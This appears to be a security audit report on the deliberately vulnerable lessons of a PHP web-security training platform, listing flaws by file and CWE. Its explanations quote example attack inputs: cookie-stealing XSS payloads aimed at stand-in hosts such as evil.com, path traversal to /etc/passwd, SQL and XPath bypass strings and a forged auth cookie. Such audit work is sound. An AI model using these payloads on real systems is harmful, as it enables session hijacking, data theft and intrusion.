
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped `$_POST['user']` and `$_POST['resource']`
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: Both `$_POST['user']` (line 73) and `$_POST['resource']` (line 69, interpolated at line 74) are reflected directly into the HTML response (`$this->htmlContent`) without any output encoding such as `htmlspecialchars()`. An attacker can craft a POST request (e.g., `user=<script>document.location='//evil.com/?c='+document.cookie</script>` or a malicious `resource` value) and lure an authenticated victim to submit it; the injected JavaScript executes in the victim's browser session, enabling cookie/session theft, request forgery on behalf of the victim, or defacement of the lesson page. The XSS is also triggerable via a second-order vector since `$userRoleTitle` is echoed unescaped.

### [MEDIUM] Authorization decision based on attacker-controlled user identity
- **File**: `challenges/single/AccessControlMatrix/index.php:68`
- **CWE**: CWE-285
- **Evidence**:
```php
if (isset($_POST['user'])) {
    $userId = $this->getUserId($_POST['user']);
    $resource = $_POST['resource'];
    $userRole = \jf::$RBAC->Users->AllRoles($userId);
    $userRoleTitle = $userRole[0]['Title'];

    $string = "<h4>User $_POST[user] [".
        $userRoleTitle."] requested Resource $resource : ";

    if (\jf::Check($resource, $userId)) {
```
- **Explanation**: The identity used for the authorization check (`\jf::Check($resource, $userId)`) is taken verbatim from the client-supplied `$_POST['user']` parameter instead of the authenticated server-side session. Any caller can impersonate any user in the matrix (e.g., `user=Shivam` who holds the `account_manager` permission, or `user=Mark` for admin-level resources) simply by sending the chosen name in the POST body, gaining access to resources belonging to other roles. This is the classic broken access control pattern the lesson demonstrates, but as implemented the server performs its privilege decision purely on untrusted input, so any resource exposed through this check can be reached by an unauthorized party.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (any user — even unauthenticated — can delete arbitrary users)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: Authorization is enforced only in the presentation layer (`showScreen2()` renders the "Delete" button solely for `admin`). The server-side handler performs no session/identity validation and no role check: the fetched role is used only to mark the lesson complete, never to gate the deletion. `$loggedUser` is never verified to be non-null, so a request such as `POST action=Delete&user=7` from a low-privileged employee (or, since the session value is never checked, even an anonymous visitor) deletes any user record via `deleteUser($_POST['user'])`. Impact: complete bypass of the business-layer access control and arbitrary destruction of user accounts/data.

### [HIGH] Insecure direct object reference: View action exposes any user's PII and credit card data without authorization
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:205`
- **CWE**: CWE-639
- **Evidence**:
```php
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```php
private function showScreen3()
{

    $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` fetches and renders the full record of whichever `user` id is supplied in the POST body — first/last name, street, city, phone, salary, credit card number (`cc_no`) and card limit. Employees are restricted to their own record only in the UI (the `<select>` in `showScreen2()`), but the server performs no ownership, role, or even login check before rendering the data. An attacker can iterate the sequential ids (`user=1..7`) and harvest every user's PII and payment-card details. Impact: unauthenticated mass disclosure of sensitive personal and financial data.

### [MEDIUM] Passwords stored and compared in cleartext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```php
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
return (count($userResult) > 0 ? 1: 0);
```
```php
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
```
- **Explanation**: Passwords are persisted verbatim (`'larry'`, `'moe'`, `'john'`, ... in the seed data at lines 306-321) and authentication is a direct equality match against the stored value. No hashing (bcrypt/argon2) is used. Any read access to the database (backup leak, SQL injection elsewhere, log/debug exposure) immediately yields every user's working credentials. Impact: full credential compromise of all accounts.

### [MEDIUM] CSRF on state-changing actions (Delete/Logout) — no anti-CSRF tokens
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:120`
- **CWE**: CWE-352
- **Evidence**:
```php
<form class="form-horizontal" method="POST">
```
```php
<input type="submit" value="Delete" name="action" class="btn btn-default">
```
- **Explanation**: The forms rendered at lines 120 and 159 (and the corresponding handlers at lines 83-107) rely solely on ambient session cookies; no CSRF token is embedded in the forms or validated server-side. An attacker-controlled page can auto-submit a POST (e.g., `action=Delete&user=7`) that will execute with the victim's session when an authenticated admin/manager visits it, silently deleting arbitrary users. Impact: forged state-changing requests against authenticated users.

### [LOW] Credit card numbers stored in cleartext in the database
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:302`
- **CWE**: CWE-312
- **Evidence**:
```php
street varchar(100), city varchar(50), phone varchar(20), salary int, cc_no varchar(20),
cc_limit varchar(10))
```
- **Explanation**: Full primary account numbers (e.g., `'2578546969853547'`, `'4437334565679921'`) are stored unencrypted and are additionally rendered verbatim in `showScreen3()`. No encryption/tokenization is applied to this PCI data. A database compromise directly exposes usable card numbers, in violation of PCI-DSS requirement 3. Impact: payment-card data exposure on any DB read access.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Authentication bypass via fail-open exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:87`
- **CWE**: CWE-288
- **Evidence**:
```
                try {
                    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                        // Login successful using valid credentials
                        // Do nothing
                    } else {
                        // Login not successful. Delete the session, show the message
                        $this->deleteSessionData(self::SESSION_NAME);
                        $this->addErrorMessage("Invalid username or password");
                    }
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The attacker-controlled username is written to the session *before* credential validation (line 76). If an exception is thrown during the credential check — e.g., by submitting the form with the `password` parameter removed entirely, causing `$_POST['password']` to be an undefined index (converted to an exception by the framework's error handler) — the `deleteSessionData()` call never executes. The catch block swallows the error and treats the login as successful. The attacker is then authenticated as an arbitrary username without ever supplying valid credentials (line 99 `getSessionData()` succeeds and `showWelcomeMessage()` renders). The `catch (\Exception $e)` block makes *any* error during validation result in granted access instead of denied access — the classic "fail open" pattern.

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` originates from `$_POST['username']` (stored in the session at line 76) and is interpolated into HTML output without any HTML-encoding. An attacker submits a username such as `<script>document.location='//evil.example/?c='+document.cookie</script>` while omitting the `password` parameter; the fail-open path (finding above) keeps the session alive, and the payload is rendered on every subsequent page view for that session. Because the injection point is a POST parameter, an attacker can also host an auto-submitting form that logs a victim into the attacker-controlled session and executes script in the victim's browser (session/cookie theft, action forgery).

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/FailOpenAuthentication/index.php:31`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Authentication credentials are hardcoded as plaintext constants. Anyone with access to the source (e.g., a public repository or a source-disclosure bug) learns valid credentials ("webgoat"/"webgoat"). Credentials should be stored in a properly hashed form (e.g., `password_hash()`) in configuration outside the codebase, not as comparable plaintext constants.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Forced browsing: admin configuration page accessible without authorization
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-425
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The application routes requests whose URL ends in `/conf` directly to the administrative configuration page (`showConfig()`), which exposes admin functionality ("reset the admin password"). There is no authentication or authorization check of any kind before serving this page — no session validation, role check, or capability check. Any unauthenticated attacker can bypass the intended navigation flow and access the protected admin page simply by guessing/requesting the unlinked URL (e.g., `http://host/index.php?__r=.../conf` or any path ending in `/conf`), which is the classic forced-browsing/direct-request attack. Impact: unauthorized access to an admin configuration interface, enabling an attacker to reset/take over the admin account.

## challenges/single/ForgotPassword/index.php

### [HIGH] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The admin username and its plaintext password are hardcoded as class constants. Anyone who obtains the source (public repository, deployment artifact, exposed backup, or via this very lesson's output at line 81) learns valid admin credentials for the application. Passwords must never be stored reversibly or in source; they should be salted hashes (e.g., `password_hash()`) in a credential store, and secrets should live outside the codebase.

### [HIGH] Insecure password recovery: plaintext password disclosed after brute-forceable secret question, no rate limiting
- **File**: `challenges/single/ForgotPassword/index.php:73-82`
- **CWE**: CWE-640
- **Evidence**:
```
        if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
            // If the submission is correct
            $this->setCompleted(true);
            ...
            //Show the password
            $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
            $this->htmlContent .= $message;
        } else {
            //Invalid combination
            $this->addErrorMessage("Invalid Request.");
        }
```
- **Explanation**: The "forgot password" flow authenticates the user with a single low-entropy knowledge question ("favorite color") and then returns the account's actual plaintext password in the HTTP response. There is no lockout, CAPTCHA, or rate limiting on failed attempts (the lesson's own hints confirm this), and the answer space is a handful of common color words. An attacker enumerates colors against the `admin` account, receives the real password after a few unthrottled requests, and achieves full account takeover. A secure design uses a one-time, short-lived, securely generated reset token delivered out-of-band, and never reveals the existing password.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag, readable via JavaScript
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, carrying a session-style token (`SESSION-123456678`), is explicitly set with the `httponly` argument as `false` (7th parameter). The cookie is therefore exposed to `document.cookie`, so any XSS payload running in the same origin (the lesson's own category is XSS) can exfiltrate the token, e.g. `new Image().src='//attacker/?c='+document.cookie`, enabling session hijacking. The hardened path on line 76 (`httponly=true`) is only applied when the client submits `httpOnly=true`; the default state always leaves the cookie readable to scripts.

### [LOW] Session cookie transmitted without Secure flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-614
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `secure` parameter (6th argument) is `null`, which defaults to `false`, so the browser will also transmit the cookie over plaintext HTTP. A network attacker performing a man-in-the-middle attack can intercept (or fix) the cookie value. This applies to both `setcookie()` calls (lines 60 and 76), including the "hardened" variant on line 76 which only sets `httponly` but never `secure`.

### [LOW] Lesson completion granted based on client-controlled input
- **File**: `challenges/single/HTTPOnly/index.php:81-83`
- **CWE**: CWE-807
- **Evidence**:
```
if (isset($_POST['success'])) {
     $this->setCompleted(true);
}
```
- **Explanation**: The server marks the lesson as completed solely on the presence of a client-supplied `success` POST parameter, with no verification that the user actually performed the exercise. Any user can bypass the challenge with a single request (e.g. `curl -d "success=1" ...`), undermining the integrity of the platform's progress tracking and allowing arbitrary completion of lessons.

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via client-controlled hidden form field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-472
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    $amountCharged = $_POST['quantity'] * $_POST['price'];
    $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

    if ($_POST['price'] < 3000) {
        $this->setCompleted(true);
    }
}
```
- **Explanation**: The server trusts the `price` value submitted by the client (transmitted via a hidden HTML form field, as stated in the lesson hints) and uses it directly to compute the amount charged to the user's credit card. Hidden fields are fully attacker-controlled: an attacker only needs to intercept the POST request (e.g., with a proxy or by editing the DOM) and change `price` to any value — e.g., `1` — causing the application to charge an arbitrary (essentially zero) amount for the purchase. This is a business-logic/parameter-tampering flaw that in a real commerce flow results in direct financial loss (purchasing goods at attacker-chosen prices). The price (and quantity) must be derived from server-side data (e.g., a product ID looked up against a server-side price catalog), never from client-supplied values.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized user input
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `$_POST['username']` parameter is URL-decoded and then directly concatenated into the HTML output (`$this->htmlContent`) without any HTML entity encoding or output escaping. An attacker can submit a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` or `<img src=x onerror=alert(1)>` as the username, and the injected JavaScript will execute in the browser of any user who views the page. This can be used to steal session cookies, perform actions on behalf of the victim, or redirect them to a malicious site. The `str_replace("\n", "<br>", ...)` on line 71 only converts newlines to HTML line breaks and provides no protection against script injection.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
    private function getWeatherInfo($id = null)
    {

        if ($id == null) {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME);
        } else {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
        }
    }
```
- **Explanation**: The `$id` argument, which is supplied directly from user input at line 106 (`$this->getWeatherInfo($_POST['station'])`), is concatenated into the SQL string without any sanitization, type-casting, or parameterized binding. An attacker can submit a crafted `station` value (e.g. `101 OR 1=1`, or a `UNION SELECT` payload) to manipulate the query, return arbitrary rows from the `weather_info` table (which is what marks the lesson complete at line 121), and — depending on the privileges of the DB user behind `\jf::SQL` — extract data from other tables in the database. The fix is to use a prepared statement with a bound parameter (e.g. `WHERE station = ?`) or cast the input to an integer.

### [MEDIUM] Reflected XSS via unescaped POST parameter in HTML output
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
            $this->htmlContent .= "<div class='alert alert-warning'>
                SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated directly into the HTML response without `htmlspecialchars()` or any other output encoding. An attacker can host an auto-submitting form that POSTs a payload such as `station=<script>document.location='//evil.com/?c='+document.cookie</script>`; when a victim triggers the submission, the attacker's JavaScript executes in the context of the application's origin, allowing session/cookie theft or actions on behalf of the victim. The same pattern also renders query result fields (lines 111–115) unescaped, so any attacker-controlled data reaching the table compounds the issue. Encode all user-derived output with a context-appropriate escaping function.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
if (isset($_POST['file'])) {

    $fileName = $_POST['file'];
    $filePath = $allowedDir.$fileName;

    if (file_exists($filePath)) {
        // Add pre tags so that file is displayed in actual format
        $this->htmlContent .= "$fileName<pre>";
        $this->htmlContent .= file_get_contents($filePath);
        $this->htmlContent .= "</pre>";
```
- **Explanation**: The user-supplied `$_POST['file']` value is concatenated directly onto the allowed directory (`$allowedDir.$fileName`) with no canonicalization, `realpath()` check, basename extraction, or allow-list. The `file_exists()` check does not restrict traversal — it only confirms the resolved path exists. An attacker simply POSTs `file=../../../../etc/passwd` (or `file=../../../config/db.php`, `file=../../.htaccess`, etc.) and `file_get_contents()` returns the contents of any file readable by the web-server user, which is then rendered back in the page. This allows exfiltration of OS files, application configuration, and credential material. The only "control" in the code (`strpos($fileName, "/") != false` at line 95) is the lesson's success check, not a security control.

### [LOW] Reflected XSS — unescaped `$_POST['file']` echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw, attacker-controlled `$_POST['file']` value is interpolated into the HTML response without `htmlspecialchars()` (the `<option>` values built from directory listings at line 77 are likewise unescaped). Because the reflection only occurs after `file_exists($allowedDir.$fileName)` succeeds, exploitation requires the injected markup to be part of a resolvable path — e.g., via null-byte truncation on legacy PHP (< 5.3.4) such as `file=../../../../etc/passwd\0<script>alert(document.cookie)</script>`, or in deployments where the attacker can influence a filename on disk. Where achievable, this yields script execution in the victim's session (session hijacking, action forging). The missing output encoding is a concrete flaw even though the `file_exists()` gate limits reliable exploitation, hence LOW severity.

## challenges/single/SessionFixation/index.php

### [MEDIUM] Reflected XSS via Host header / request URI injected into an HTML attribute
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
$anchor = "<a href='?'";
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";

$this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
```
- **Explanation**: `$_SERVER['HTTP_HOST']` (attacker-controlled via the `Host` request header) and `$_SERVER['REQUEST_URI']` (attacker-controlled path/query string) are interpolated into a single-quoted `href` attribute with no HTML-attribute encoding, and the result is emitted into the page through `$this->htmlContent`. A victim who follows a crafted URL such as `https://victim-host/.../SessionFixation?x='onmouseover=alert(document.cookie)//` closes the attribute early and injects arbitrary HTML/JavaScript that executes in the victim's browser/session. The `Host` header can additionally be poisoned to point the generated link at an attacker-controlled origin (link/icon injection, script injection where the server accepts arbitrary Host values).

### [LOW] Stored XSS — user-supplied "email" content rendered without HTML encoding
- **File**: `challenges/single/SessionFixation/index.php:148` (stored at line 79)
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: `$_POST['content']` is only checked with `strpos($_POST['content'], "?SID=")` (line 76) and is then stored and echoed verbatim into the page's HTML. A submission such as `<script>alert(document.cookie)</script>?SID=x` executes as JavaScript when stage 2 is rendered. Because the payload is persisted in the session, it re-fires on every stage-2 render. As written the payload lands in the submitting user's own session (self-XSS), but no CSRF token is added anywhere in this handler, so an attacker page that submits the stage-1 form on behalf of a logged-in victim can plant persistent script content in the victim's session.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: The login credentials are hardcoded in source code (and additionally disclosed verbatim in the hints at line 67: `'Stage 3: Log in as Jane with user name jane and password tarzan'`). Hardcoded, never-rotated secrets are visible to anyone with repository/source access and cannot be revoked without a code change; if the same pattern or credential is reused for a real account, it grants unauthorized login. Here they are compared directly against user-supplied `$_POST['username']`/`$_POST['password']` (line 89), so the fixed credential is the only thing gating the "authenticated" stage.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie — weak reversible encoding with hardcoded salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131`
- **CWE**: CWE-327
- **Evidence**:
```
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
```php
    if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
        $this->showWelcomeMessage(self::USERNAME1);
    } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
        $this->showWelcomeMessage(self::USERNAME2);
    } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
        // If the cookie is correctly guessed
        $this->showWelcomeMessage(self::USERNAME3);
        $this->setCompleted(true);
    }
```
- **Explanation**: The authentication cookie is the only proof of identity (there is no server-side session), and its value is fully deterministic and trivially reversible: each character of `username + "12345"` is shifted by +1 and the string is reversed. There is no secret key, no randomness, and no signature. An attacker who knows (or guesses) a username can compute the valid cookie offline — e.g. for user `alice`, `encode("alice12345")` = `"65432fdjmb"` — and set `AuthCookie=65432fdjmb` to be authenticated as that user at lines 89–100 without ever logging in. This is a complete authentication bypass allowing impersonation of any account.

### [MEDIUM] Hardcoded credentials and hardcoded salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
```php
        if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: Valid usernames and passwords are hardcoded in the source, and the password is identical to the username (`webgoat`/`webgoat`, `owasp`/`owasp`). The `SALT = "12345"` used to build the auth cookie is also hardcoded, so it provides zero secrecy — anyone with access to the source (or the shipped package) knows both the login credentials and the cookie-generation secret, enabling direct login and offline cookie forgery for every account, including the `alice` account that is never given a login form path.

### [LOW] Session cookie set without Secure, HttpOnly, or SameSite attributes
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```
                setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
```php
            setcookie(self::AUTH_COOKIE, "", time() - 3600);
```
- **Explanation**: All `setcookie()` calls (lines 72, 75, 84) omit the `$secure`, `$httponly`, and `$samesite` parameters. The authentication cookie is therefore transmitted over plain HTTP where it can be intercepted, and it is readable by client-side JavaScript, so any XSS or network attacker can steal the cookie and replay it to hijack the session.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: Unsanitized user-supplied `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression, so an attacker can break out of the quoted literals and alter the query logic. For example, submitting `username = ' or '1'='1` (with any password) makes the predicate evaluate to true for every node, bypassing the credential check entirely. Because the code treats `count($employees) > 1` as a successful login (line 76–79) and echoes every matched record (lines 81–88), a payload such as `' or 1=1 or '` returns all employee nodes, leaking loginIDs, account numbers, and salaries from `employees.xml`. Impact: authentication bypass and disclosure of the entire user dataset stored in the XML file. (Note: this is the deliberately vulnerable lesson code of a WebGoat-style training challenge, but the flaw is real and exploitable exactly as shipped.)

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped `pin` parameter echoed into HTML
- **File**: `challenges/single/XSS1/index.php:72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The attacker-controlled `$_POST['pin']` value is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`/`htmlentities`) or context-aware escaping. Since `is_numeric()` fails for any non-numeric input, the error branch is guaranteed to reflect arbitrary attacker-supplied markup back into the page. An attacker can host an auto-submitting form that posts `pin=<script>new Image().src='//evil.tld/?c='+encodeURIComponent(document.cookie)</script>` (or an `<img src=x onerror=...>` payload) to a victim; the injected JavaScript executes in the application's origin, allowing theft of session cookies (the lesson hints explicitly reference the `JSESSIONID` cookie), session hijacking, and arbitrary actions on behalf of the victim.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
```
```
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
```
- **Explanation**: Attacker-supplied input from `$_POST['message']` (line 65) is persisted to the database via `addMessage()` without any sanitization, and later rendered into the HTML response at line 78 by string interpolation directly into markup, with no output encoding (e.g., `htmlspecialchars()`). Because the payload is stored in the `lesson_XSS2_messages` table, it is served to *every* user who loads the page, not just the attacker. An attacker can submit a message such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` to execute arbitrary JavaScript in the context of any visitor's session, enabling session hijacking/cookie theft, credential capture, keylogging, or a self-propagating stored-XSS worm. The impact is amplified by the fact that the payload persists until messages are explicitly deleted. (Note: the SQL statements themselves use parameterized queries via `\jf::SQL()` with a constant table name, so no SQL injection is present — the flaw is purely the missing HTML output encoding.)

## challenges/single/XSS3/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized POST input
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
```
- **Explanation**: The attacker-controlled `message` POST parameter is passed directly to `addMessage()` with no validation, sanitization, or output encoding anywhere in the request flow. Messages added through this API are rendered back into the lesson page HTML by the lesson framework, so the payload is reflected into the response. An attacker can craft a request with `submit=1` and `message=<script>fetch('https://evil.example/?c='+document.cookie)</script>` (or an `<img onerror=...>` payload); when the resulting page is rendered, the script executes in the victim's browser context, allowing session-cookie theft, credential capture, or arbitrary client-side actions under the victim's session. The lesson's own hints ("`&lt;script&gt;` will not work...") confirm that no encoding is applied to content rendered in this lesson.

### [LOW] Cross-Site Request Forgery (CSRF) on lesson state change
- **File**: `challenges/single/XSS3/index.php:65`
- **CWE**: CWE-352
- **Evidence**:
```
        if (isset($_POST['success'])) {     // If the submission is correct
            $this->setCompleted(true);
        }
```
- **Explanation**: The handler that marks the lesson as completed performs no CSRF-token verification and no same-origin check; it trusts any POST request containing a `success` parameter. An attacker can host a page that auto-submits a form to this endpoint while the victim is authenticated, silently marking lessons as completed (and likewise toggling state via the unprotected `reset()` path), corrupting the integrity of user progress data. Impact is limited to manipulation of training-progress state, hence LOW severity.
